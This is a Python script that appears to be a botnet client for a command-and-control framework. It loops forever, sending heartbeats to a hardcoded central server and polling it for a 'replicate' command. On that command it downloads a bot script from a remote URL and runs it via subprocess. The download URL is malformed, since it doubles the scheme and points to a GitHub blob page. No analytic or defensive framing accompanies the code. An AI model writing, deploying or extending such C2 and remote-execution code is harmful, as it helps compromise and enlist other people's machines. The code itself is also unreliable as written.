import requests
import time
import os
import subprocess
import sys

# Define the central server URL
CENTRAL_SERVER_URL = 'http://192.168.8.119'
BOT_SCRIPT_URL = 'http://https://github.com/dotbatmann/CatC2/blob/main/bot.py/'

def send_request(command):
    try:
        # Added a timeout to prevent the script from hanging indefinitely
        response = requests.post(CENTRAL_SERVER_URL, json={'command': command}, timeout=10)
        response.raise_for_status()  # Raises an exception for 4XX or 5XX errors
        return response.json()
    except (requests.exceptions.RequestException, ValueError) as e:
        print(f"Error sending request: {e}")
        return None

def download_bot_script():
    try:
        response = requests.get(BOT_SCRIPT_URL, timeout=10)
        response.raise_for_status()
        with open('bot.py', 'wb') as f:
            f.write(response.content)
        return True
    except requests.exceptions.RequestException as e:
        print(f"Error downloading bot script: {e}")
        return False

def install_bot_script():
    try:
        # Use sys.executable to ensure the correct python/pip environment is used
        subprocess.run([sys.executable, '-m', 'pip', 'install', 'requests'], check=True)
        subprocess.run([sys.executable, 'bot.py'], check=True)
        return True
    except (subprocess.CalledProcessError, FileNotFoundError) as e:
        print(f"Error installing/running bot script: {e}")
        return False

def main():
    print("Bot service started...")
    while True:
        # Send a heartbeat to the server
        send_request('heartbeat')
        
        # Check if the bot script should replicate
        # Fix: Handle the case where send_request returns None
        response = send_request('check_replicate')
        if response and 'replicate' in response:
            print("Replication signal received. Downloading script...")
            if download_bot_script():
                print("Downloading successful. Installing...")
                install_bot_script()
            else:
                print("Failed to download script.")
        
        time.sleep(5)

if __name__ == '__main__':
    main()
